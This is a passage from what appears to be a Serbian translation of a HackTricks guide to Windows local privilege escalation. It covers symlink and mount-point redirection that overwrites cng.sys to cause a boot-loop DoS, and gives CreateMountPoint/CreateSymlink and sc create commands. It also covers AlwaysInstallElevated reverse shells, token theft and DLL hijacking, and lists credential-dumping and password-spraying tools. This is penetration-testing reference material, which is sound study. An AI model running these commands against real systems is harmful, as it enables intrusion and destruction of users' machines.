```
C:\Config.Msi::$INDEX_ALLOCATION
```

**Резултат**: SYSTEM брише `C:\Config.Msi`.

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>Од прављења произвољне фасцикле до трајног ускраћивања услуге

Искористите примитив који вам омогућава да **направите произвољну фасциклу као SYSTEM/администратор** — чак и ако **не можете да уписујете датотеке** или **поставите слабе дозволе**.

Направите **фасциклу** (не датотеку) са именом **критичног Windows управљачког програма**, нпр.:
```
C:\Windows\System32\cng.sys
```

- Ова путања обично одговара управљачком програму у режиму језгра `cng.sys`.
- Ако је **унапред направите као фасциклу**, Windows неће моћи да учита стварни управљачки програм при покретању.
- Затим Windows покушава да учита `cng.sys` током покретања.
- Наилази на фасциклу, **не успева да пронађе стварни управљачки програм** и **руши систем или зауставља покретање**.
- **Нема резервне опције** ни **могућности опоравка** без спољне интервенције (нпр. поправке покретања или приступа диску).

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>Од привилегованих путања за евиденције/резервне копије и OM симболичких веза до произвољног преписивања датотека / ускраћивања покретања

Када **привилегована услуга** уписује евиденције/извезене податке на путању прочитану из **конфигурације која се може мењати**, преусмерите ту путању помоћу **симболичких веза Object Manager-а и NTFS тачака монтирања** да бисте привилеговано уписивање претворили у произвољно преписивање (чак и **без** SeCreateSymbolicLinkPrivilege).<sup>[[15]](#references)</sup>

**Захтеви**
- Конфигурациона датотека у којој је сачувана циљна путања може да се мења од стране нападача (нпр. `%ProgramData%\...\.ini`).
- Могућност креирања тачке монтирања на `\RPC Control` и симболичке везе до OM датотеке (James Forshaw [алати за тестирање симболичких веза](https://github.com/googleprojectzero/symboliclink-testing-tools)).<sup>[[16]](#references)[[17]](#references)</sup>
- Привилегована операција која уписује податке на ту путању (дневник, извоз, извештај).

**Пример ланца**
1. Прочитајте конфигурацију да бисте сазнали одредиште привилегованог дневника, нпр. `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` у `C:\ProgramData\ICONICS\IcoSetup64.ini`.
2. Преусмерите путању без администраторских права:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. Сачекајте да привилегована компонента упише дневник (нпр. администратор покрене „пошаљи пробни SMS“). Упис се сада врши у `C:\Windows\System32\cng.sys`.
4. Прегледајте преписано одредиште (хексадецималним/PE парсером) да бисте потврдили оштећење; поновно покретање приморава Windows да учита измењену путању управљачког програма → **DoS у облику петље при покретању**. Ово се може применити и на било коју заштићену датотеку коју ће привилегована услуга отворити ради уписа.

> `cng.sys` се обично учитава из `C:\Windows\System32\drivers\cng.sys`, али ако копија постоји у `C:\Windows\System32\cng.sys`, може прво да се покуша њено учитавање, што је чини поузданим одредиштем за DoS напад неважећим подацима.



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**Од високог нивоа интегритета до SYSTEM-а**

### <span class="translation-source-anchor" id="new-service"></span>**Нова услуга**

Ако већ радите у процесу са високим нивоом интегритета, **пут до SYSTEM-а** може бити једноставан: само **креирајте и покрените нову услугу**:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> Приликом креирања бинарне датотеке услуге проверите да ли је она важећа услуга или да ли бинарна датотека брзо обавља потребне радње, јер ће бити угашена након 20 секунди ако није важећа услуга.

### AlwaysInstallElevated

Из процеса са високим нивоом интегритета можете покушати да **укључите ставке регистра AlwaysInstallElevated** и **инсталирате** обрнуту командну шкољку помоћу омотача _**.msi**_ .\
[Више информација о повезаним кључевима регистра и начину инсталирања _.msi_ пакета налази се овде.](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>Висок ниво интегритета + привилегија SeImpersonate до SYSTEM-а

**Možete** [**pronaći kod ovde**](seimpersonate-from-high-to-system.md).

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>Од SeDebug + SeImpersonate до пуних привилегија токена

Ако имате те привилегије токена (вероватно ћете их наћи у процесу који већ има висок ниво интегритета), моћи ћете да **отворите готово сваки процес** (осим заштићених процеса) помоћу привилегије SeDebug, **копирате токен** процеса и креирате **произвољан процес помоћу тог токена**.\
Овом техником се обично **бира било који процес који ради као SYSTEM и има све привилегије токена** (_да, можете пронаћи SYSTEM процесе без свих привилегија токена_).\
**Možete pronaći** [**primer koda koji izvršava predloženu tehniku ovde**](sedebug-+-seimpersonate-copy-token.md).

### <span class="translation-source-anchor" id="named-pipes"></span>**Именоване цеви**

Meterpreter користи ову технику за ескалацију привилегија у `getsystem`. Техника се састоји од **креирања цеви, а затим креирања или злоупотребе сервиса за уписивање у ту цев**. Затим ће **сервер** који је креирао цев користећи привилегију **`SeImpersonate`** моћи да **имитира токен** клијента цеви (сервиса) и добије привилегије SYSTEM.\
Ако желите да [**сазнате више о именованим цевима, прочитајте ово**](#named-pipe-client-impersonation).\
Ако желите да прочитате пример [**преласка са високог нивоа интегритета на System помоћу именованих цеви, прочитајте ово**](from-high-integrity-to-system-with-name-pipes.md).

### <span class="translation-source-anchor" id="dll-hijacking"></span>Отимање DLL-ова

Ако успете да **отмете DLL** који **учитава** **процес** који се извршава као **SYSTEM** , моћи ћете да извршите произвољан код са тим дозволама. Стога је отимање DLL-ова такође корисно за ову врсту ескалације привилегија, а уз то га је **много лакше извести из процеса са високим нивоом интегритета** , јер такав процес има **дозволе за упис** у фасцикле које се користе за учитавање DLL-ова.\
**Možete** [**saznati više o Dll hijacking-u ovde**](dll-hijacking/index.html).

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**Од администратора или Network Service до System**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

### <span class="translation-source-anchor" id="from-local-service-or-network-service-to-full-privs"></span>Од LOCAL SERVICE или NETWORK SERVICE до потпуних привилегија

**Прочитајте:** [**https://github.com/itm4n/FullPowers**](https://github.com/itm4n/FullPowers)

## <span class="translation-source-anchor" id="more-help"></span>Додатна помоћ

[Статичке Impacket бинарне датотеке](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="useful-tools"></span>Корисни алати

**Најбољи алат за проналажење вектора локалне ескалације привилегија у Windows-у:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

**PowerShell**

[**PrivescCheck**](https://github.com/itm4n/PrivescCheck)\
[**PowerSploit-Privesc(PowerUP)**](https://github.com/PowerShellMafia/PowerSploit) **-- Проверава погрешне конфигурације и осетљиве датотеке (**[**погледајте овде**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)**). Откривено.**\
[**JAWS**](https://github.com/411Hall/JAWS) **-- Proverite da li postoje pogrešne konfiguracije i prikupite informacije (**[**proverite ovde**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)).\
[**privesc** ](https://github.com/enjoiz/Privesc)**-- Проверава погрешне конфигурације**\
[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) **-- Извлачи сачуване информације о сесијама из програма PuTTY, WinSCP, SuperPuTTY, FileZilla и RDP. Користите -Thorough локално.**\
[**Invoke-WCMDump**](https://github.com/peewpw/Invoke-WCMDump) **-- Извлачи акредитиве из Credential Manager-а. Откривено.**\
[**DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray) **-- Проба прикупљених лозинки широм домена**\
[**Inveigh**](https://github.com/Kevin-Robertson/Inveigh) **-- Inveigh је алатка за лажно представљање ADIDNS/LLMNR/mDNS услуга и нападе типа „човек у средини“, написана у PowerShell-у.**\
[**WindowsEnum**](https://github.com/absolomb/WindowsEnum/blob/master/WindowsEnum.ps1) **-- Основно испитивање Windows-а ради проналажења могућности за ескалацију привилегија**\
[~~**Sherlock**~~](https://github.com/rasta-mouse/Sherlock) **~~**~~ -- Претрага познатих познатих рањивости за ескалацију привилегија (ЗАСТАРЕЛО, заменило га је решење Watson)\
[~~**WINspect**~~](https://github.com/A-mIn3/WINspect) -- Локалне провере **(потребна су администраторска права)**

**Извршне датотеке**

[**Watson**](https://github.com/rasta-mouse/Watson) -- Претрага познатих рањивости за ескалацију привилегија (потребно је компајлирати помоћу VisualStudio-а) ([**унапред компајлирана верзија**](https://github.com/carlospolop/winPE/tree/master/binaries/watson))\
[**SeatBelt**](https://github.com/GhostPack/Seatbelt) -- Претражује хост у потрази за погрешним конфигурацијама (више служи за прикупљање информација него за ескалацију привилегија) (мора да се компајлира) ([**унапред компајлирана верзија**](https://github.com/carlospolop/winPE/tree/master/binaries/seatbelt))\
[**LaZagne**](https://github.com/AlessandroZ/LaZagne) **-- Извлачи акредитиве из великог броја програма (унапред компајлирана .exe датотека на GitHub-у)**\
[**SharpUP**](https://github.com/GhostPack/SharpUp) **-- Пренос алатке PowerUp на C#**\
[~~**Beroot**~~](https://github.com/AlessandroZ/BeRoot) **~~**~~ -- Провера погрешних конфигурација (унапред компајлирана извршна датотека на GitHub-у). Не препоручује се. Не ради добро у Win10.\
[~~**Windows-Privesc-Check**~~](https://github.com/pentestmonkey/windows-privesc-check) -- Провера могућих погрешних конфигурација (.exe датотека из Python-а). Не препоручује се. Не ради добро у Win10.

**Бат**

[**winPEASbat** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)-- Алатка направљена на основу ове објаве (за исправан рад јој није потребан accesschk, али може да га користи).

**Локално**

[**Windows-Exploit-Suggester**](https://github.com/GDSSecurity/Windows-Exploit-Suggester) -- Чита излаз команде **systeminfo** и препоручује експлоите који функционишу (локални Python)\
[**Windows Exploit Suggester Next Generation**](https://github.com/bitsadmin/wesng) -- Чита излаз команде **systeminfo** и препоручује експлоите који функционишу (локални Python)

**Meterpreter**

_multi/recon/local_exploit_suggestor_

Пројекат морате компајлирати помоћу одговарајуће верзије .NET-а ([погледајте овде](https://rastamouse.me/2018/09/a-lesson-in-.net-framework-versions/)). Да бисте видели која је верзија .NET-а инсталирана на циљном рачунару, можете да покренете:

```
C:\Windows\microsoft.net\framework\v4.0.30319\MSBuild.exe -version #Compile the code with the version given in "Build Engine version" line
```





## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Основе ескалације привилегија у Windows-у](http://www.fuzzysecurity.com/tutorials/16.html)
- [2] [Ескалација привилегија искоришћавањем недовољно строгих дозвола фасцикли](http://www.greyhathacker.net/?p=738)
- [3] [Ескалација привилегија у Windows-у — подсетник](http://it-ovid.blogspot.com/2012/02/windows-privilege-escalation.html)
- [4] [lpeworkshop - Radionica o lokalnoj eskalaciji privilegija na Windowsu / Linuxu](https://github.com/sagishahar/lpeworkshop)
- [5] [DerbyCon 3.0 - Napadi na Windows: AT je nova crna (Rob Fuller i Chris Gates)](https://www.youtube.com/watch?v=_8xJaaQlpBo)
- [6] [Eskalacija privilegija - Windows - Kompletan OSCP vodič](https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_windows.html)
- [7] [Windows - Eskalacija privilegija - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
- [8] [Vodič za eskalaciju privilegija na Windowsu](https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/)
- [9] [Kontrolna lista za eskalaciju privilegija na Windowsu](https://github.com/netbiosX/Checklists/blob/master/Windows-Privilege-Escalation.md)
- [10] [Eskalacija privilegija na Windowsu](https://github.com/frizb/Windows-Privilege-Escalation)
- [11] [Metode eskalacije privilegija na Windowsu za penetracione testere](https://pentest.blog/windows-privilege-escalation-methods-for-pentesters/)
- [12] [0xdf – HTB/VulnLab JobTwo: fišing putem Word VBA makroa preko SMTP-a → dešifrovanje hMailServer akreditiva → Veeam CVE-2023-27532 do SYSTEM-a](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [13] [HTB Reaper: curenje format stringa + prepisivanje steka (BOF) → VirtualAlloc ROP (RCE) i krađa tokena kernela](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [14] [Check Point Research – U potrazi za Srebrnom lisicom: mačka i miš u senkama kernela](https://research.checkpoint.com/2025/silver-fox-apt-vulnerable-drivers/)
- [15] [Unit 42 – Ranjivost privilegovanog sistema datoteka prisutna u SCADA sistemu](https://unit42.paloaltonetworks.com/iconics-suite-cve-2025-0921/)
- [16] [Alati za testiranje simboličkih veza – upotreba alata CreateSymlink](https://github.com/googleprojectzero/symboliclink-testing-tools/blob/main/CreateSymlink/CreateSymlink_readme.txt)
- [17] [Veza s prošlošću. Zloupotreba simboličkih veza u Windowsu](https://infocon.org/cons/SyScan/SyScan%202015%20Singapore/SyScan%202015%20Singapore%20presentations/SyScan15%20James%20Forshaw%20-%20A%20Link%20to%20the%20Past.pdf)
- [18] [Почивај у миру, RegPwn – MDSec](https://www.mdsec.co.uk/2026/03/rip-regpwn/)
- [19] [RegPwn BOF (BOF port za Cobalt Strike)](https://github.com/Flangvik/RegPwnBOF)
- [20] [ZDI - Node.js: poverenje koje izneverava — opasno razrešavanje modula u Windowsu](https://www.thezdi.com/blog/2026/4/8/nodejs-trust-falls-dangerous-module-resolution-on-windows)
- [21] [Node.js moduli: učitavanje iz fascikli `node_modules`](https://nodejs.org/api/modules.html#loading-from-node_modules-folders)
- [22] [npm package.json: `optionalDependencies`](https://docs.npmjs.com/cli/v11/configuring-npm/package-json#optionaldependencies)
- [23] [Nadzor procesa (Procmon)](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon)
- [24] [Trail of Bits - Rešeni izazovi kontrolne liste za C/C++](https://blog.trailofbits.com/2026/05/05/c/c-checklist-challenges-solved/)
- [25] [Microsoft Learn - Funkcija RtlQueryRegistryValues](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-rtlqueryregistryvalues)
- [26] [PowerShell галерија – NtObjectManager](https://www.powershellgallery.com/packages/NtObjectManager/2.0.1)
- [27] [Безбедносна зона - CVE-2026-36213](https://github.com/sec-zone/CVE-2026-36213)
- [28] [sec-zone - Otmica binarnih datoteka servisa](https://github.com/sec-zone/Hijack-service-binaries)
- [29] [Pwn2Own sa Microslop-om: povezivanje CLDFLT-a i uslova utrke u DirectX jezgru za eskalaciju privilegija u Windowsu](https://dungnm.hashnode.dev/pwn2own-with-microslop)
- [30] [Jedan I/O Ring da vlada svima: potpuna primitiva za eksploataciju čitanja/pisanja u Windowsu 11](https://windows-internals.com/one-i-o-ring-to-rule-them-all-a-full-read-write-exploit-primitive-on-windows-11/)
- [31] [Zloupotreba proizvoljnog brisanja datoteka za eskalaciju privilegija i drugi sjajni trikovi](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks)
- [32] [thezdi/PoC – eksploatacioni kod za FilesystemEoPs](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs)
- [33] [GoSecure – napadi na WSUS, 2. deo: CVE-2020-1013, jednodnevna ranjivost za lokalnu eskalaciju privilegija u Windowsu 10](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/)
- [34] [Windows 7: istraživanje Menadžera akreditiva i Windows trezora](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)
- [35] [jas502n – PoC za CVE-2019-1388](https://github.com/jas502n/CVE-2019-1388)
- [36] [research.nccgroup.com – Delegiranje zasnovano na resursima Kerberos-a sa ograničenjima: kada promena slike dovede do eskalacije privilegija](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation)
- [37] [blog.ropnop.com – izdvajanje privatnih SSH ključeva iz SSH agenta u Windowsu 10](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent)
- [38] [SpecterOps – pretvaranje serverske infrastrukture za ažuriranja u fabrikе za pravljenje zadnjih vrata (0_o) – 1. deo](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-1/)
- [39] [SpecterOps – pretvaranje serverske infrastrukture za ažuriranja u fabrike za pravljenje zadnjih vrata (0_o) – 2. deo](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-2/)
- [40] [bagelByt3s – NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious)
- [41] [Exodus Intelligence – eskalacija privilegija brisanjem fascikle programa Microsoft Windows Installer](https://blog.exodusintel.com/2026/07/06/microsoft-windows-installer-folder-delete-privilege-escalation/)
- [42] [Microsoft Security Response Center – CVE-2025-27727](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-27727)
- [43] [MDSec – Total Recall: vraćanje koracima do NT AUTHORITY\SYSTEM](https://www.mdsec.co.uk/2026/02/total-recall-retracing-your-steps-back-to-nt-authoritysystem/)
- [44] [NCC Group – savetodavno obaveštenje o eskalaciji privilegija putem pomeraja deljene memorije u Windows MIDI Services](https://nccgroup.com/research/technical-advisory-microsoft-windows-midi-service-module-escalation-of-privileges-cve-2026-62688)
- [45] [HTB: Eloquia – zamena zaključane .NET servisne izvršne datoteke](https://0xdf.gitlab.io/2026/10/17/htb-eloquia.html)
{{#include ../../banners/hacktricks-training.md}}
